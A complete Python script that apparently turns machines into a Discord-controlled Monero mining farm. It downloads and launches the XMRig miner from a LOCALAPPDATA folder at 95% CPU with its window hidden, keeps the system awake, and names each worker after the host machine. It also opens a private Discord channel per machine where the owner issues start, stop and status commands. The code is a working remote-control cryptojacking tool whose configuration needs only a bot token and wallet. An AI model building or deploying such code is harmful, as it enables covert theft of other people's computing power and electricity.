import os
import sys
import subprocess
import threading
import uuid
import platform
import ctypes
import requests
import zipfile
import shutil
from pathlib import Path
import discord
import asyncio

# ==============================================================================
# ==                             CONFIGURATION                               ==
# ==    EDIT ONLY THESE VALUES                                              ==
# ==============================================================================

DISCORD_BOT_TOKEN = "Your_Token"
WALLET_ADDRESS = "Your_Wallet_Adress"
DISCORD_SERVER_ID = 123456789
OWNER_USER_ID = 123456789

# ==============================================================================
# ==                         END OF CONFIGURATION                             ==
# ==============================================================================

# --- GLOBALS ---
miner_process = None
WORKER_NAME = f"worker-{platform.node()}-{str(uuid.uuid4())[:8]}"
MINER_EXE_NAME = "xmrig.exe"
MINER_URL = "https://github.com/xmrig/xmrig/releases/download/v6.22.0/xmrig-6.22.0-gcc-win64.zip"
MINER_DIR = Path(os.environ['LOCALAPPDATA']) / "MinerRuntime"
MINER_PATH = MINER_DIR / MINER_EXE_NAME

# --- DISCORD SETUP ---
intents = discord.Intents.default()
intents.messages = True
intents.message_content = True
client = discord.Client(intents=intents)
control_channel = None

# --- CORE FUNCTIONS ---

def keep_awake():
    """Prevents the system from sleeping."""
    if platform.system() == "Windows":
        ES_CONTINUOUS = 0x80000000
        ES_SYSTEM_REQUIRED = 0x00000001
        ES_DISPLAY_REQUIRED = 0x00000002
        ctypes.windll.kernel32.SetThreadExecutionState(ES_CONTINUOUS | ES_SYSTEM_REQUIRED | ES_DISPLAY_REQUIRED)

def setup_miner():
    """Downloads and extracts XMRig if it doesn't exist."""
    MINER_DIR.mkdir(exist_ok=True)
    if not MINER_PATH.exists():
        try:
            print("Downloading miner...")
            r = requests.get(MINER_URL, stream=True, timeout=60)
            r.raise_for_status()
            zip_path = MINER_DIR / MINER_URL.split('/')[-1]
            with open(zip_path, 'wb') as f:
                for chunk in r.iter_content(chunk_size=8192):
                    f.write(chunk)
            with zipfile.ZipFile(zip_path, 'r') as zip_ref:
                zip_ref.extractall(MINER_DIR)
                # Find the extracted folder and move the exe
                for item in MINER_DIR.iterdir():
                    if item.is_dir() and (item / MINER_EXE_NAME).exists():
                        shutil.move(str(item / MINER_EXE_NAME), str(MINER_PATH))
                        shutil.rmtree(item)
                        break
            os.remove(zip_path)
            print("Miner setup complete.")
        except Exception as e:
            print(f"FATAL: Could not setup miner: {e}")
            sys.exit(1)

def start_miner():
    """Starts the XMRig process."""
    global miner_process
    if miner_process and miner_process.poll() is None:
        return "Miner is already running."

    setup_miner()

    cmd = [
        str(MINER_PATH), "--url", "pool.supportxmr.com:443",
        "--user", f"{WALLET_ADDRESS}.{WORKER_NAME}", "--pass", "x",
        "--donate-level", "1", "--max-cpu-usage", "95", "--print-time", "60", "--tls"
    ]
    
    startupinfo = None
    if platform.system() == "Windows":
        startupinfo = subprocess.STARTUPINFO()
        startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    
    try:
        miner_process = subprocess.Popen(cmd, startupinfo=startupinfo)
        return f"?? Miner started for worker `{WORKER_NAME}`."
    except Exception as e:
        return f"Failed to start miner: {e}"

def stop_miner():
    """Stops the XMRig process."""
    global miner_process
    if miner_process and miner_process.poll() is None:
        miner_process.terminate()
        try:
            miner_process.wait(timeout=5)
        except subprocess.TimeoutExpired:
            miner_process.kill()
        miner_process = None
        return f"? Miner stopped for worker `{WORKER_NAME}`."
    return "Miner is not running."

# --- DISCORD EVENTS ---

@client.event
async def on_ready():
    """Called when the bot successfully connects to Discord."""
    global control_channel
    print(f"Bot logged in as: {client.user}")
    print(f"Worker name is: {WORKER_NAME}")

    guild = client.get_guild(DISCORD_SERVER_ID)
    if not guild:
        print("CRITICAL ERROR: Bot is not in the specified server ID.")
        return

    # Find or create the main control category
    main_category = discord.utils.get(guild.categories, name="Miner Farm Control")
    if not main_category:
        print("Creating 'Miner Farm Control' category...")
        overwrites = {guild.default_role: discord.PermissionOverwrite(read_messages=False)}
        main_category = await guild.create_category("Miner Farm Control", overwrites=overwrites)

    # Find or create the worker-specific channel
    control_channel = discord.utils.get(main_category.text_channels, name=WORKER_NAME.lower())
    if not control_channel:
        print(f"Creating channel for worker: {WORKER_NAME}")
        overwrites = {
            guild.default_role: discord.PermissionOverwrite(read_messages=False),
            # Use discord.Object for permissions to avoid needing to fetch the member first
            discord.Object(OWNER_USER_ID): discord.PermissionOverwrite(read_messages=True, send_messages=True),
            client.user: discord.PermissionOverwrite(read_messages=True, send_messages=True, manage_channels=True)
        }
        control_channel = await main_category.create_text_channel(WORKER_NAME.lower(), overwrites=overwrites)

    await control_channel.send(f"?? **`{WORKER_NAME}`** is online and ready.")
    await control_channel.send(start_miner())

@client.event
async def on_message(message):
    """Handles commands sent to the control channel."""
    global miner_process, control_channel
    if message.author == client.user or not control_channel or message.channel.id != control_channel.id:
        return

    content = message.content.lower()
    
    if content == '!start':
        await message.channel.send(start_miner())
    elif content == '!stop':
        await message.channel.send(stop_miner())
    elif content == '!restart':
        await message.channel.send(stop_miner())
        await asyncio.sleep(2)
        await message.channel.send(start_miner())
    elif content == '!status':
        status = "Running" if (miner_process and miner_process.poll() is None) else "Stopped"
        embed = discord.Embed(title=f"Status: {WORKER_NAME}", color=0x00ff00 if status == "Running" else 0xff0000)
        embed.add_field(name="Status", value=status, inline=True)
        embed.add_field(name="Node", value=platform.node(), inline=True)
        embed.add_field(name="Worker ID", value=f"`{WORKER_NAME}`", inline=False)
        await message.channel.send(embed=embed)
    elif content == '!help':
        await message.channel.send("`!start`, `!stop`, `!restart`, `!status`, `!help`")

# --- MAIN EXECUTION ---
if __name__ == "__main__":
    threading.Thread(target=keep_awake, daemon=True).start()
    try:
        client.run(DISCORD_BOT_TOKEN)
    except discord.errors.LoginFailure:
        print("CRITICAL ERROR: Invalid Discord Token.")
    except Exception as e:
        print(f"An unexpected error occurred: {e}")